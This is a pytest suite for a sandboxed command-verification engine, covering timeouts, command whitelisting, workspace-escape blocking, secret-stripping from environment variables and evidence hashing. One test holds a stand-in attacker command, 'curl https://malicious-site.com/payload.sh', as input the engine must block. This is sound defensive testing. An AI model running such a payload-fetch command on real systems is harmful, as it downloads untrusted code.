"""Comprehensive test suite for TASK-1.3: Independent Verification Engine."""

from dataclasses import FrozenInstanceError
import os
import sys
import pytest
from src.verification import (
    VerificationEngine,
    VerificationSpec,
    VerificationResult,
    VerificationCommandResult,
    VerificationStatus,
    compute_evidence_hash,
    sanitize_environment,
)


@pytest.fixture
def workspace_dir(tmp_path):
    """Provides an isolated workspace directory."""
    ws = tmp_path / "verif_workspace"
    ws.mkdir(parents=True, exist_ok=True)
    return str(ws)


@pytest.fixture
def engine(workspace_dir):
    """Provides a VerificationEngine instance scoped to the test workspace."""
    return VerificationEngine(default_workspace_boundary=workspace_dir)


# =============================================================================
# 1. Successful & Failed Execution Tests
# =============================================================================

@pytest.mark.asyncio
async def test_verification_success_pass(engine, workspace_dir):
    """Verifies that successful commands produce a PASS status with raw evidence."""
    script_path = os.path.join(workspace_dir, "pass_script.py")
    with open(script_path, "w", encoding="utf-8") as f:
        f.write("print('verification_ok')\n")

    spec = VerificationSpec(
        name="test_pass_suite",
        commands=('python pass_script.py',),
        working_directory=workspace_dir,
    )

    result = await engine.execute_verification(task_id="task-pass-001", spec=spec)

    assert result.passed is True
    assert result.status == VerificationStatus.PASS
    assert len(result.command_results) == 1
    assert result.command_results[0].exit_code == 0
    assert "verification_ok" in result.command_results[0].stdout
    assert result.evidence_hash != ""


@pytest.mark.asyncio
async def test_verification_nonzero_exit_fail(engine, workspace_dir):
    """Verifies that non-zero exit codes produce a FAIL status and capture stderr."""
    script_path = os.path.join(workspace_dir, "fail_script.py")
    with open(script_path, "w", encoding="utf-8") as f:
        f.write("import sys\nsys.stderr.write('err_msg\\n')\nsys.exit(2)\n")

    spec = VerificationSpec(
        name="test_fail_suite",
        commands=('python fail_script.py',),
        working_directory=workspace_dir,
    )

    result = await engine.execute_verification(task_id="task-fail-001", spec=spec)

    assert result.passed is False
    assert result.status == VerificationStatus.FAIL
    assert len(result.command_results) == 1
    assert result.command_results[0].exit_code == 2
    assert "err_msg" in result.command_results[0].stderr


# =============================================================================
# 2. Timeout & Process Tree Cleanup Tests
# =============================================================================

@pytest.mark.asyncio
async def test_verification_timeout_and_process_cleanup(engine, workspace_dir):
    """Verifies that commands exceeding timeout are killed and marked TIMEOUT."""
    script_path = os.path.join(workspace_dir, "timeout_script.py")
    with open(script_path, "w", encoding="utf-8") as f:
        f.write("import time\ntime.sleep(10)\n")

    spec = VerificationSpec(
        name="test_timeout_suite",
        commands=('python timeout_script.py',),
        working_directory=workspace_dir,
        timeout_seconds=0.5,
    )

    result = await engine.execute_verification(task_id="task-timeout-001", spec=spec)

    assert result.passed is False
    assert result.status == VerificationStatus.TIMEOUT
    assert len(result.command_results) == 1
    assert result.command_results[0].timed_out is True
    assert "timed out" in result.command_results[0].stderr


# =============================================================================
# 3. Security Boundary & Command Whitelisting Tests
# =============================================================================

@pytest.mark.asyncio
async def test_verification_blocks_unauthorized_commands(engine, workspace_dir):
    """Verifies that unapproved/arbitrary commands are blocked before subprocess creation."""
    spec = VerificationSpec(
        name="test_blocked_suite",
        commands=("curl https://malicious-site.com/payload.sh",),
        working_directory=workspace_dir,
    )

    result = await engine.execute_verification(task_id="task-blocked-001", spec=spec)

    assert result.passed is False
    assert result.status == VerificationStatus.BLOCKED
    assert result.command_results[0].exit_code == -1
    assert "blocked" in result.command_results[0].stderr.lower()


@pytest.mark.asyncio
async def test_verification_blocks_working_directory_escape(engine, tmp_path, workspace_dir):
    """Verifies that working directories outside the workspace boundary are blocked."""
    outside_dir = tmp_path / "outside_dir"
    outside_dir.mkdir(parents=True, exist_ok=True)

    spec = VerificationSpec(
        name="test_escaped_dir_suite",
        commands=('python -c "print(1)"',),
        working_directory=str(outside_dir),
    )

    result = await engine.execute_verification(task_id="task-escape-001", spec=spec, workspace_boundary=workspace_dir)

    assert result.passed is False
    assert result.status == VerificationStatus.BLOCKED
    assert "escapes" in result.command_results[0].stderr


# =============================================================================
# 4. Environment Sanitization Tests
# =============================================================================

def test_environment_sanitization(monkeypatch):
    """Verifies that sensitive environment variables are stripped while safe ones are kept."""
    monkeypatch.setenv("GEMINI_API_KEY", "super-secret-gemini-key")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "secret-aws")
    monkeypatch.setenv("SSH_AUTH_SOCK", "/tmp/ssh.sock")
    monkeypatch.setenv("CUSTOM_SAFE_VAR", "safe_val")

    clean_env = sanitize_environment(extra_env={"EXPLICIT_VAR": "explicit_val"})

    assert "GEMINI_API_KEY" not in clean_env
    assert "AWS_SECRET_ACCESS_KEY" not in clean_env
    assert "SSH_AUTH_SOCK" not in clean_env
    assert clean_env.get("CUSTOM_SAFE_VAR") == "safe_val"
    assert clean_env.get("EXPLICIT_VAR") == "explicit_val"
    assert "PATH" in clean_env


# =============================================================================
# 5. Output Bounding & Truncation Tests
# =============================================================================

@pytest.mark.asyncio
async def test_verification_output_bounding(engine, workspace_dir):
    """Verifies that massive stdout is bounded to prevent memory exhaustion."""
    script_path = os.path.join(workspace_dir, "bound_script.py")
    with open(script_path, "w", encoding="utf-8") as f:
        f.write("print('A' * 10000)\n")

    spec = VerificationSpec(
        name="test_bounded_output_suite",
        commands=('python bound_script.py',),
        working_directory=workspace_dir,
        max_output_bytes=500,  # 500 bytes limit
    )

    result = await engine.execute_verification(task_id="task-bound-001", spec=spec)

    assert result.passed is True
    assert "[TRUNCATED: max stdout limit reached]" in result.command_results[0].stdout
    assert len(result.command_results[0].stdout.encode("utf-8")) < 2000


# =============================================================================
# 6. Cryptographic Evidence Hashing & Immutability Tests
# =============================================================================

def test_evidence_hashing_determinism_and_sensitivity():
    """Verifies that evidence hash is deterministic and sensitive to any evidence change."""
    r1 = VerificationCommandResult(
        command="pytest",
        working_directory="/test",
        duration_seconds=1.2345,
        exit_code=0,
        stdout="passed",
        stderr="",
    )
    r2 = VerificationCommandResult(
        command="pytest",
        working_directory="/test",
        duration_seconds=1.2345,
        exit_code=0,
        stdout="passed",
        stderr="",
    )

    hash1 = compute_evidence_hash([r1])
    hash2 = compute_evidence_hash([r2])
    assert hash1 == hash2

    # Change stdout
    r_modified_stdout = VerificationCommandResult(
        command="pytest",
        working_directory="/test",
        duration_seconds=1.2345,
        exit_code=0,
        stdout="failed",
        stderr="",
    )
    hash_diff = compute_evidence_hash([r_modified_stdout])
    assert hash1 != hash_diff


def test_verification_result_immutability():
    """Verifies that VerificationResult and VerificationSpec cannot be mutated."""
    spec = VerificationSpec(name="frozen_spec")
    with pytest.raises(FrozenInstanceError):
        spec.name = "mutated"  # type: ignore

    res = VerificationResult(task_id="task-1", passed=True)
    with pytest.raises(FrozenInstanceError):
        res.passed = False  # type: ignore


# =============================================================================
# 7. Multi-Command Sequential Suite Tests
# =============================================================================

@pytest.mark.asyncio
async def test_multi_command_verification_suite(engine, workspace_dir):
    """Verifies multi-command verification where a single failure determines overall failure."""
    s1 = os.path.join(workspace_dir, "step1.py")
    with open(s1, "w", encoding="utf-8") as f:
        f.write("print('step 1 ok')\n")
    s2 = os.path.join(workspace_dir, "step2.py")
    with open(s2, "w", encoding="utf-8") as f:
        f.write("import sys; sys.exit(1)\n")
    s3 = os.path.join(workspace_dir, "step3.py")
    with open(s3, "w", encoding="utf-8") as f:
        f.write("print('step 3 ok')\n")

    spec = VerificationSpec(
        name="multi_command_suite",
        commands=(
            'python step1.py',
            'python step2.py',
            'python step3.py',
        ),
        working_directory=workspace_dir,
    )

    result = await engine.execute_verification(task_id="task-multi-001", spec=spec)

    assert result.passed is False
    assert result.status == VerificationStatus.FAIL
    assert len(result.command_results) == 3
    assert result.command_results[0].status == VerificationStatus.PASS
    assert result.command_results[1].status == VerificationStatus.FAIL
    assert result.command_results[2].status == VerificationStatus.PASS
